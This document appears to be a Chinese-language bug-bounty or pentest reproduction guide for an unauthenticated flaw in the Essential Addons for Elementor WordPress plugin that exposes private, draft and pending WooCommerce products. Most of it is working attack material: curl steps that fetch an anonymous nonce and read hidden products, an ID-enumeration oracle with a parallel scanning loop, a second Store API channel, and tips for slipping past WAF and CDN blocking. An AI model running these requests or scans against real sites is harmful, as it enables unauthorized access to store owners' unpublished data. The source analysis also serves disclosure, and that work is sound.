# Essential Addons for Elementor — eael_product_quickview_popup 未授权读取非公开商品

## 定性

- 类型：WordPress 插件 admin-ajax **nopriv** 动作缺失 `post_status` 可见性校验（CVE-2026-1004，vuln_class = auth-validate control）
- 组件：`essential-addons-for-elementor-lite`，影响区间 ≤6.5.5，实测版本 **6.0.15**
- 效果：**零凭据**读回 `status=private / draft / pending` 的 WooCommerce 商品完整 quick view 渲染结果 —— 标题、完整描述、全部面额/变体选项、分类、SKU、加入购物车表单
- 重要限定：门禁是一个 nonce（action `essential-addons-elementor`），但**该 nonce 由同插件的另一个 nopriv 动作 `eael_get_token` 匿名签发**，因此它不构成任何身份边界。不是"绕过了管理员鉴权"，是"根本没有可见性校验"

## 前置条件

1. 目标为 WordPress + WooCommerce，且 Essential Addons for Elementor（Lite/Pro）已激活
2. 版本落在受影响区间（先用 readme.txt 锚定，不要凭页面指纹猜）
3. 站点存在非公开状态（private / draft / pending）的 product —— 这是命中率的关键，私有商品数量通常很少
4. 出口直连源站：`curl --noproxy '*'`，经本机代理/TLS 中间层容易被改写或断连，造成假阴性

## 复现

```bash
T=https://<target>
UA='curl/8.18.0'                       # 也可换浏览器 UA
C="curl -4 -sk --noproxy '*' -A $UA"

# 0) 版本锚定（命中才继续）
$C "$T/wp-content/plugins/essential-addons-for-elementor-lite/readme.txt" | grep -i 'Stable tag'

# 1) 匿名自取 nonce（无需任何 Cookie / 账号）
$C -X POST "$T/wp-admin/admin-ajax.php" -d 'action=eael_get_token'
# 期望：200  {"success":true,"data":{"nonce":"<10位hex>"}}

NONCE=$($C -X POST "$T/wp-admin/admin-ajax.php" -d 'action=eael_get_token' \
        | python3 -c 'import sys,json;print(json.load(sys.stdin)["data"]["nonce"])')

# 2) 核心：读非公开商品
$C -X POST "$T/wp-admin/admin-ajax.php" \
   --data-urlencode 'action=eael_product_quickview_popup' \
   --data-urlencode "security=$NONCE" \
   --data-urlencode 'product_id=<PRIVATE_ID>' \
   --data-urlencode 'page_id=24' \
   --data-urlencode 'widget_id=gcf1x1' \
   -o qv.json -w '[%{http_code} %{size_download}B]\n'

python3 - <<'EOF'
import json,re
d=json.load(open('qv.json')); h=d['data']
print('success=',d['success'])
print('post_status=',set(re.findall(r'status-(publish|private|draft|pending)',h)))
print(re.sub(r'<[^>]+>',' ',h)[:500])     # 标题/描述/面额一览
EOF
```

命中长得像这样：`HTTP 200 / ≈29KB`，`post_class` 内含 `status-private`，去标签后能看到商品名、完整描述、`50 USD 75 USD 100 USD …` 面额列表和 `Add to cart`。

`page_id` / `widget_id` 只影响样式与 widget 设置：源码判空条件是三者同时为空才 `wp_send_json_error()`，只给 `product_id` 一般也能出内容。若渲染结构不完整，从前台任意含 quick view 按钮的商品列表页 HTML 里 grep `eael_product_quickview_popup` / `data-widget_id`，取真实值即可。

## 判据（三条必须同时成立，缺一条就是误报）

```bash
# (a) 非公开状态被回吐：post_class 含 status-private / status-draft / status-pending
grep -o 'status-[a-z]*' qv.json | sort -u

# (b) 阴性对照：同一 id 在任何匿名前台入口都拿不到
$C "$T/?p=<PRIVATE_ID>"                  -o /dev/null -w '%{http_code}\n'   # 期望 404
$C "$T/?post_type=product&p=<PRIVATE_ID>" -o /dev/null -w '%{http_code}\n'  # 期望 404
$C "$T/product/<slug>/"                  -o /dev/null -w '%{http_code}\n'   # 期望 404
$C "$T/wp-json/wc/store/v1/products?search=<slug>"                          # 期望 []（集合端点会过滤）
# 已发布商品做阳性对照：GET /?p=<PUB_ID> 应为 301/200 正常跳转

# (c) 过的是真 nonce 门，不是"统一返回 200 的拦截层"
$C -X POST "$T/wp-admin/admin-ajax.php" \
   -d 'action=eael_product_quickview_popup&security=deadbeef12&product_id=<PRIVATE_ID>&page_id=24&widget_id=x' \
   -w '\n[%{http_code}]\n'                 # 期望 403 / 2B  "-1"
$C -X POST "$T/wp-admin/admin-ajax.php" -d 'action=zzz_not_exist_1x' \
   -w '\n[%{http_code}]\n'                 # 期望 400 / 1B  "0"
```

同一 URL 上 400 / 403 / 205B / 3KB / 30KB 多种响应形态并存，说明没有 WAF 同质化伪造，结论可用。

## 批量发现非公开商品（三态分类 oracle）

同一个 handler 对三类输入有稳定区分，可直接拿来做 id 扫描：

| 输入 | 响应 | 判据 |
|---|---|---|
| 不存在的 id / 非 product 类型 | 200，≈205B | body `There has been a critical error on this website.`（`wc_get_product` 返回 false 后未判空直接崩） |
| 已发布父商品 | 200，30–32KB | `post_class` 含 `status-publish` |
| 变体 id | 200，≈3KB | `type-product_variation` |
| **非公开商品** | 200，≈29KB | `post_class` 含 `status-private` / `status-draft` / `status-pending` |

```bash
# 低并发按 id 邻居块扫（命中率低，别全量暴力打）
seq 1 20000 | xargs -P5 -I{} sh -c '
  r=$(curl -4 -sk --noproxy "*" -A "curl/8.18.0" -m 15 \
      -d "action=eael_product_quickview_popup&security='$NONCE'&product_id={}&page_id=24&widget_id=x" \
      "https://<target>/wp-admin/admin-ajax.php")
  echo "$r" | grep -q "status-private\|status-draft\|status-pending" && echo "HIT {}"
  sleep 0.03'
```

先拿全部已发布商品 id 做基线（`/wp-json/wc/store/v1/products?per_page=100&page=N` 的 `id`），把已知 id 剔掉再扫，噪声会小很多。

## 第二条通道（同 id，顺带确认）

WooCommerce Store API 的单商品路由同样不过滤非公开状态：

```bash
curl -4 -sk --noproxy '*' "$T/wp-json/wc/store/v1/products/<PRIVATE_ID>"
# 期望 200 + 完整商品对象（id/name/slug/permalink/short_description/prices…）
```

注意区分：**集合**端点 `/wc/store/v1/products?search=` 会过滤掉非公开商品（返回 `[]`），**单商品**路由不会。这条可作为交叉验证，但上报主体仍是 eael quickview（它是无需知道存在的 id 就能稳定取到渲染结果的入口）。

## 源码坐实（官方 essential-addons-for-elementor-lite.6.0.15.zip）

`includes/Traits/Ajax_Handler.php`

- `:48-49` `add_action('wp_ajax_nopriv_eael_product_quickview_popup', …)` / `add_action('wp_ajax_eael_product_quickview_popup', …)` → 匿名可达
- `:565-588` `function eael_product_quickview_popup()`：
  ```php
  check_ajax_referer('essential-addons-elementor', 'security');   // 唯一门禁
  $widget_id  = sanitize_key($_POST['widget_id']);
  $product_id = absint($_POST['product_id']);
  $page_id    = absint($_POST['page_id']);
  if ($widget_id == '' && $product_id == '' && $page_id == '') wp_send_json_error();
  $product = wc_get_product($product_id);
  $post    = get_post($product_id);
  setup_postdata($post);
  $settings = $this->eael_get_widget_settings($page_id, $widget_id);
  HelperClass::eael_product_quick_view($product, $settings, $widget_id);  // 直接渲染
  wp_send_json_success($data);
  ```
  全函数**无 `post_status` 判断、无 `get_post_status()`、无 `current_user_can`、无商品归属校验**。
- `:1152` `eael_get_token()` = `wp_create_nonce('essential-addons-elementor')`，同样注册为 nopriv → nonce 可匿名自取，门禁形同虚设。

## 常见失败原因

- **400 / 1B `0`**：action 未注册 —— 插件未激活 / 版本不含该动作 / 安全插件禁用了 admin-ajax 的 nopriv 分支
- **403 / 2B `-1`**：nonce 不对 —— 用了过期或其他 action 的 nonce。`eael_get_token` 被禁时可改从前台含 quick view 按钮的页面 HTML/JS 里取（`data-nonce` / `eael.nonce`）
- **200 但 body 是整页 HTML / Cloudflare 挑战页**：WAF 或 CDN 拦截 —— 换 UA、直连源站、降频
- **200 / ≈205B critical error**：`product_id` 不存在或不是 product 类型，不是漏洞未命中
- **200 但 data 为空 / 无 post_class**：widget 设置缺失，补真实 `page_id` + `widget_id` 重试

## 边界与不要做的事

- 只能证"读到非公开商品"，**不等于能下单/发卡**。非公开商品能否加购、能否结算是另一条未验证的面，不要混进结论
- 扫描前先算好私有商品数量的**下界**再写报告（本次只命中 1 个，id 空间未全扫，不能写成"全量清单"）
- 只读动作，别对非公开商品做任何写操作